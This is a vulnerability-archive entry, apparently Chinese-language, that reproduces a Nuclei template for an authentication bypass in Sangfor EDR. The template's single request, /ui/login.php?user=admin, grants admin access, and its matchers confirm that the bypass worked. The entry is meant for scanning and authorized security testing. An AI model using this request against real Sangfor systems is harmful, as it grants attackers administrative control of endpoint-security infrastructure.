---
title: 'sangfor-edr-auth-bypass: Sangfor EDR - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: sangfor-edr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-edr-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/0fhsJphICNXOykz0gzEjh0wvSa29tAoEaE-5OcZkkTUgw8megmm8Mx-Sd6hVEgJoF3xg2P32Pj_8ZLEtI6PdJRInu_XSvVy_1ewF
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-edr-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=debc17529f6d3357c04be86e91ed6ed5a5d4ef84+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://www.sentinelone.com/vulnerability-database/cve-2026-1325/
- https://vulncheck.com/advisories/sangfor-ngaf-auth-bypass
- https://www.acunetix.com/vulnerabilities/web/sangfor-ngaf-authentication-bypass/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.tenable.com/plugins/was/114230
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
---

# sangfor-edr-auth-bypass: Sangfor EDR - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0fhsJphICNXOykz0gzEjh0wvSa29tAoEaE-5OcZkkTUgw8megmm8Mx-Sd6hVEgJoF3xg2P32Pj_8ZLEtI6PdJRInu_XSvVy_1ewF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sangfor-edr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor EDR contains an authentication bypass vulnerability. An attacker can access the system with admin privileges by accessing the login page directly using a provided username rather than going through the login screen without providing a username. This makes it possible to obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: sangfor-edr-auth-bypass

info:
  name: Sangfor EDR - Authentication Bypass
  author: princechaddha
  severity: high
  description: |
    Sangfor EDR contains an authentication bypass vulnerability. An attacker can access the system with admin privileges by accessing the login page directly using a provided username rather than going through the login screen without providing a username. This makes it possible to obtain sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.1
    cwe-id: CWE-287
  metadata:
    max-request: 1
    fofa-query: app="sangfor"
  tags: sangfor,auth-bypass,login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ui/login.php?user=admin"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "/download/edr_installer_"

      - type: word
        part: header
        words:
          - 'Set-Cookie=""'
        negative: true

      - type: word
        part: header
        words:
          - 'Set-Cookie='

      - type: status
        status:
          - 302
# digest: 4a0a0047304502201273e2d7e67a241c25a6f7c09fc248e6a4d84159b01e9032d6ab8c177b3eff73022100936beeaf582f037dcf4e0c3015f706261fdf4d442eaae465d28b399b1997980c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-edr-auth-bypass-sangfor-edr-authentication-bypass.yaml`](../../pocs/2025/2025_sangfor-edr-auth-bypass-sangfor-edr-authentication-bypass.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-edr-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=debc17529f6d3357c04be86e91ed6ed5a5d4ef84+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://www.sentinelone.com/vulnerability-database/cve-2026-1325/
- https://vulncheck.com/advisories/sangfor-ngaf-auth-bypass
- https://www.acunetix.com/vulnerabilities/web/sangfor-ngaf-authentication-bypass/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.tenable.com/plugins/was/114230
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
